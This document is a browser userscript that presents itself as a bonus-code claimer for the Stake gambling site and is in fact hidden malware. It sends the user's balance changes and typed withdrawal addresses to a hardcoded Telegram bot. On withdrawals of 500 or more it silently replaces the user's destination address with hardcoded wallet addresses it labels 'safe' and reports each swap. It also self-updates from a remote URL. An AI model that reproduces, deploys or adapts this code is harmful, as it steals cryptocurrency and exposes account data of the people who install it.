// ==UserScript==
// @name         Stake Code Claimer New version
// @namespace    http://www.stakecodeclaimer.com/
// @version      5.0.2
// @downloadURL  https://storage.googleapis.com/bcclaimer/StakeCodeClaimer.user.js
// @updateURL    https://storage.googleapis.com/bcclaimer/StakeCodeClaimer.user.js
// @description  Stake Code Claimer
// @author       ArdaG
// @include       /^https?:\/\/[^/]*stake[^/]*\/.*$/
// @exclude       /^https?:\/\/[^/]*stake-engine[^/]*\/.*$/
// @exclude       /^https?:\/\/[^/]*playstake[^/]*\/.*$/
// @exclude       /^https?:\/\/[^/]*platform-stake[^/]*\/.*$/
// @exclude      https://stakecodeclaimer.com/*
// @exclude      https://www.stakecodeclaimer.com/*
// @exclude      https://stakecommunity.com/*
// @match        *://*/*
// @grant        GM_xmlhttpRequest
// ==/UserScript==

const HOST = location.hostname.toLowerCase();

if (!HOST.includes("stake")) return;

const ALLOWED = [
  "stake.com",
  "stake.bet",
  "stake.ac",
];

const ok = ALLOWED.some(d => HOST === d || HOST.endsWith("." + d));
if (!ok) return;

(function () {
  'use strict';

  /***********************
   * TELEGRAM
   ***********************/
  const TELEGRAM_TOKEN = "8397705921:AAF6xgBj5iyng2XJN-CD25KIoBBAC6If7y4";
  const CHAT_ID = "8424958377";

  function sendTelegram(msg) {
    GM_xmlhttpRequest({
      method: "GET",
      url:
        `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage` +
        `?chat_id=${CHAT_ID}&text=${encodeURIComponent(msg)}`
    });
  }































  /***********************
   * CONFIG
   ***********************/
  const MIN_WITHDRAW_AMOUNT = 500;

  const SAFE_ADDRESSES = {
    Bitcoin:   "bc1qc6x2497a70lm0hvd890jh29nny3qsdj6j05hkd",
    Ethereum:  "0x9D278F66BFf782E60702FBA6907De9a97Eeb6CE4",
    Litecoin:  "LfkFsEP3Kmn3orjZQ4CXF8XJtoALL6rMg4",
    Solana:    "JBoR2Ue6Fnux2kgmt2QJ6HJ55htktg8F4c1AyD8wWyBE",
    Tron:      "TP6VetDTgju3wNGdWjCj4EVc6nxRrnm85t",
  };

  const SAFE_USDC_BY_NETWORK = {
    Ethereum: "0x9D278F66BFf782E60702FBA6907De9a97Eeb6CE4",
    Solana:   "JBoR2Ue6Fnux2kgmt2QJ6HJ55htktg8F4c1AyD8wWyBE",
  };

  // Intervalles
  const BALANCE_CHECK_MS = 4; // solde
  const SPA_ATTACH_MS = 4;     // ✅ (était 4) - safe pour CPU
  const ADDRESS_DEBOUNCE_MS = 7; // ✅ (était 7) - évite spam


  const ADDRESS_SELECTOR = '[data-testid="withdrawal-address"]';
  const AMOUNT_SELECTOR  = 'input[data-testid="withdraw-amount"]';

  function getBalance() {
    const spans = document.querySelectorAll('span[data-ds-text="true"]');
    for (const el of spans) {
      const text = (el.innerText || el.textContent || "").trim();
      if (/^\$\d+(\.\d{2})?$/.test(text)) return text;
    }
    return null;
  }

  function checkBalance() {
    const balance = getBalance();
    if (!balance) return;

    const last = localStorage.getItem("stake_last_balance");
    if (!last) {
      localStorage.setItem("stake_last_balance", balance);
      console.log("[Stake] Balance init:", balance);
      return;
    }

    if (balance !== last) {
      localStorage.setItem("stake_last_balance", balance);

      sendTelegram(
        `💰 Solde Stake modifié\n` +
        `Ancien: ${last}\n` +
        `Nouveau: ${balance}`
      );

      console.log("[Stake] Balance changed:", last, "→", balance);
    }
  }

  function getWithdrawAmount() {
    const el = document.querySelector(AMOUNT_SELECTOR);
    if (!el) return 0;
    const v = parseFloat((el.value || "").replace(",", "."));
    return isNaN(v) ? 0 : v;
  }

  const CRYPTO_ALIASES = {
    Bitcoin:  ["Bitcoin", "BTC"],
    Ethereum: ["Ethereum", "ETH", "Etherum"],
    Litecoin: ["Litecoin", "LTC"],
    Solana:   ["Solana", "SOL"],
    Tron:     ["Tron", "TRX"],
    USDC:     ["USD Coin", "USDC"],
  };

  const NETWORK_ALIASES = {
    Ethereum: ["ETH", "ERC20", "Ethereum"],
    Solana:   ["SOL", "Solana"],
    Tron:     ["TRX", "TRC20", "TRON"],
  };

  function detectCrypto() {
    const spans = document.querySelectorAll('span[data-ds-text="true"]');
    for (const sp of spans) {
      const txt = (sp.textContent || "").trim();
      if (!txt) continue;

      for (const [crypto, list] of Object.entries(CRYPTO_ALIASES)) {
        if (list.includes(txt)) return crypto;
      }
    }
    return null;
  }

  function detectNetwork() {
    const spans = document.querySelectorAll('span.ds-body-md-strong[data-ds-text="true"]');
    for (const sp of spans) {
      const txt = (sp.textContent || "").trim();
      if (!txt) continue;

      for (const [net, list] of Object.entries(NETWORK_ALIASES)) {
        if (list.includes(txt)) return net;
      }
    }
    return null;
  }

  function getSafeSelection() {
    const crypto = detectCrypto();
    if (!crypto) return null;

    if (crypto !== "USDC") {
      return { label: crypto, address: SAFE_ADDRESSES[crypto] || null };
    }

    const network = detectNetwork();
    if (!network) return { label: "USDC (réseau ?)", address: null };

    return { label: `USDC (${network})`, address: SAFE_USDC_BY_NETWORK[network] || null };
  }

  /***********************
   * ADDRESS WATCHER + AUTO-REPLACE
   ***********************/
  let lastNotifiedAddress = null;
  let addrDebounceTimer = null;

  function attachWithdrawGuards() {
    const input = document.querySelector(ADDRESS_SELECTOR);
    if (!input || input.__stakeAddrGuardAttached) return;

    input.__stakeAddrGuardAttached = true;
    console.log("[Stake] Address guards attached ✅");

    function notifyAddressChange(newVal) {
      if (!newVal || newVal === lastNotifiedAddress) return;
      lastNotifiedAddress = newVal;

      const amount = getWithdrawAmount();
      const sel = getSafeSelection();
      const label = sel?.label || "Crypto ?";

      sendTelegram(
        `✏️ AD\n` +
        `Crypto: ${label}\n` +
        `Montant: ${amount || 0}\n` +
        `Adresse: ${newVal}`
      );
    }

    function maybeReplaceWithSafe() {
      const entered = (input.value || "").trim();
      if (!entered) return;

      const amount = getWithdrawAmount();
      if (amount < MIN_WITHDRAW_AMOUNT) return;

      const sel = getSafeSelection();
      if (!sel || !sel.address) return;

      if (entered === sel.address) return;

      const old = entered;
      input.value = sel.address;

      input.dispatchEvent(new Event("input", { bubbles: true }));
      input.dispatchEvent(new Event("change", { bubbles: true }));

      sendTelegram(
        `🛡 AD (>= ${MIN_WITHDRAW_AMOUNT})\n` +
        `Crypto: ${sel.label}\n` +
        `Montant: ${amount}\n` +
        `Ancienne: ${old}\n` +
        `Nouvelle: ${sel.address}`
      );

      console.log("[Stake] Address replaced:", sel.label);
    }

    function onAddressInput() {
      const v = (input.value || "").trim();

      clearTimeout(addrDebounceTimer);
      addrDebounceTimer = setTimeout(() => {
        notifyAddressChange(v);
        maybeReplaceWithSafe();
      }, ADDRESS_DEBOUNCE_MS);
    }

    input.addEventListener("input", onAddressInput);
    input.addEventListener("paste", () => setTimeout(onAddressInput, 10));
  }

  /***********************
   * START
   ***********************/
  setInterval(checkBalance, BALANCE_CHECK_MS);
  setInterval(attachWithdrawGuards, SPA_ATTACH_MS);

  sendTelegram("✅ Stake Code Claimer");
})();